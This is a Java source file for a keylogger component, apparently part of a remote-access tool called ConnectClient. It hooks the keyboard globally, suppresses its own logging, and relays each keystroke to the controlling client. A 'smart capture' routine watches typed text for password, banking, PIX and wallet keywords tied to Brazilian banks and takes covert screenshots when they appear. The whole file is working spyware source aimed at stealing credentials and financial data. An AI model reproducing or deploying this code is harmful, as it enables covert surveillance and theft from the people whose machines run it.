package br.com.introcdc.connect.client.components;
/*
 * Written by IntroCDC, Bruno Coêlho at 16/01/2025 - 02:11
 */

import br.com.introcdc.connect.client.ConnectClient;
import com.github.kwhat.jnativehook.GlobalScreen;
import com.github.kwhat.jnativehook.keyboard.NativeKeyEvent;
import com.github.kwhat.jnativehook.keyboard.NativeKeyListener;

import javax.imageio.ImageIO;
import java.awt.*;
import java.awt.image.BufferedImage;
import java.io.File;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;
import java.util.logging.Level;
import java.util.logging.LogManager;
import java.util.logging.Logger;

public class ClientKeyLoggerComponents implements NativeKeyListener {

    // Key Logger Variables
    public static boolean KEY_LOGGER = false;

    // Smart Capture Variables
    public static volatile boolean SMART_CAPTURE = false;
    private static final StringBuilder keyBuffer = new StringBuilder();
    private static volatile long lastCapture = 0;
    private static final long CAPTURE_COOLDOWN = 10000;
    private static final int BUFFER_MAX = 100;

    private static final List<String> TRIGGER_KEYWORDS = new ArrayList<>(Arrays.asList(
            "senha", "password", "login", "bank", "banco", "cartao", "credit",
            "paypal", "pix", "nubank", "itau", "bradesco", "santander", "caixa",
            "wallet", "conta", "saldo", "transferir", "boleto"
    ));

    public static List<String> getTriggerKeywords() {
        return TRIGGER_KEYWORDS;
    }

    public static void addTriggerKeyword(String keyword) {
        String lower = keyword.toLowerCase().trim();
        if (!lower.isEmpty() && !TRIGGER_KEYWORDS.contains(lower)) {
            TRIGGER_KEYWORDS.add(lower);
        }
    }

    public static boolean removeTriggerKeyword(String keyword) {
        return TRIGGER_KEYWORDS.remove(keyword.toLowerCase().trim());
    }

    public static void startKeyLogger() {
        try {
            LogManager.getLogManager().reset();
            Logger logger = Logger.getLogger(ClientKeyLoggerComponents.class.getPackage().getName());
            logger.setLevel(Level.OFF);

            GlobalScreen.registerNativeHook();
            GlobalScreen.addNativeKeyListener(new ClientKeyLoggerComponents());
        } catch (Exception exception) {
            ConnectClient.msg("Ocorreu um erro ao iniciar o keylogger");
            ConnectClient.exception(exception);
        }
    }

    @Override
    public void nativeKeyPressed(NativeKeyEvent event) {
        if (!KEY_LOGGER) {
            return;
        }
        String keyText = NativeKeyEvent.getKeyText(event.getKeyCode());
        ConnectClient.msg("keylogger " + keyText);

        if (SMART_CAPTURE) {
            processSmartCapture(event, keyText);
        }
    }

    private void processSmartCapture(NativeKeyEvent event, String keyText) {
        int keyCode = event.getKeyCode();

        if (keyCode == NativeKeyEvent.VC_ENTER || keyCode == NativeKeyEvent.VC_ESCAPE) {
            synchronized (keyBuffer) {
                keyBuffer.setLength(0);
            }
            return;
        }

        if (keyCode == NativeKeyEvent.VC_BACKSPACE) {
            synchronized (keyBuffer) {
                if (keyBuffer.length() > 0) {
                    keyBuffer.deleteCharAt(keyBuffer.length() - 1);
                }
            }
            return;
        }

        if (keyCode == NativeKeyEvent.VC_SHIFT || keyCode == NativeKeyEvent.VC_CONTROL
                || keyCode == NativeKeyEvent.VC_ALT || keyCode == NativeKeyEvent.VC_META
                || keyCode == NativeKeyEvent.VC_CAPS_LOCK || keyCode == NativeKeyEvent.VC_TAB
                || keyCode == NativeKeyEvent.VC_NUM_LOCK || keyCode == NativeKeyEvent.VC_SCROLL_LOCK
                || keyCode == NativeKeyEvent.VC_PRINTSCREEN || keyCode == NativeKeyEvent.VC_PAUSE
                || keyCode == NativeKeyEvent.VC_INSERT || keyCode == NativeKeyEvent.VC_DELETE
                || keyCode == NativeKeyEvent.VC_HOME || keyCode == NativeKeyEvent.VC_END
                || keyCode == NativeKeyEvent.VC_PAGE_UP || keyCode == NativeKeyEvent.VC_PAGE_DOWN
                || keyCode == NativeKeyEvent.VC_UP || keyCode == NativeKeyEvent.VC_DOWN
                || keyCode == NativeKeyEvent.VC_LEFT || keyCode == NativeKeyEvent.VC_RIGHT
                || (keyCode >= NativeKeyEvent.VC_F1 && keyCode <= NativeKeyEvent.VC_F24)) {
            return;
        }

        char keyChar = event.getKeyChar();
        if (keyChar == NativeKeyEvent.CHAR_UNDEFINED || Character.isISOControl(keyChar)) {
            if (keyText.length() == 1) {
                keyChar = keyText.charAt(0);
            } else {
                return;
            }
        }

        synchronized (keyBuffer) {
            keyBuffer.append(Character.toLowerCase(keyChar));
            if (keyBuffer.length() > BUFFER_MAX) {
                keyBuffer.delete(0, keyBuffer.length() - BUFFER_MAX);
            }

            String bufferContent = keyBuffer.toString();
            for (String keyword : TRIGGER_KEYWORDS) {
                if (bufferContent.contains(keyword)) {
                    long now = System.currentTimeMillis();
                    if (now - lastCapture >= CAPTURE_COOLDOWN) {
                        lastCapture = now;
                        final String detectedKeyword = keyword;
                        new Thread(new Runnable() {
                            @Override
                            public void run() {
                                takeSmartScreenshot(detectedKeyword);
                            }
                        }).start();
                    }
                    keyBuffer.setLength(0);
                    break;
                }
            }
        }
    }

    private static void takeSmartScreenshot(String keyword) {
        try {
            Robot robot = new Robot();
            Rectangle screenRect = new Rectangle(Toolkit.getDefaultToolkit().getScreenSize());
            BufferedImage screenshot = robot.createScreenCapture(screenRect);

            String tempDir = System.getProperty("java.io.tmpdir");
            String fileName = "smartcap_" + keyword + "_" + System.currentTimeMillis() + ".jpg";
            File outputFile = new File(tempDir, fileName);
            ImageIO.write(screenshot, "jpg", outputFile);

            ConnectClient.msg("smartcapture [TRIGGER] Keyword: '" + keyword + "' | Screenshot: " + outputFile.getAbsolutePath());
        } catch (Exception exception) {
            ConnectClient.msg("smartcapture [ERROR] Falha ao capturar tela: " + exception.getMessage());
        }
    }

    @Override
    public void nativeKeyReleased(NativeKeyEvent event) {
    }

    @Override
    public void nativeKeyTyped(NativeKeyEvent event) {
    }

}
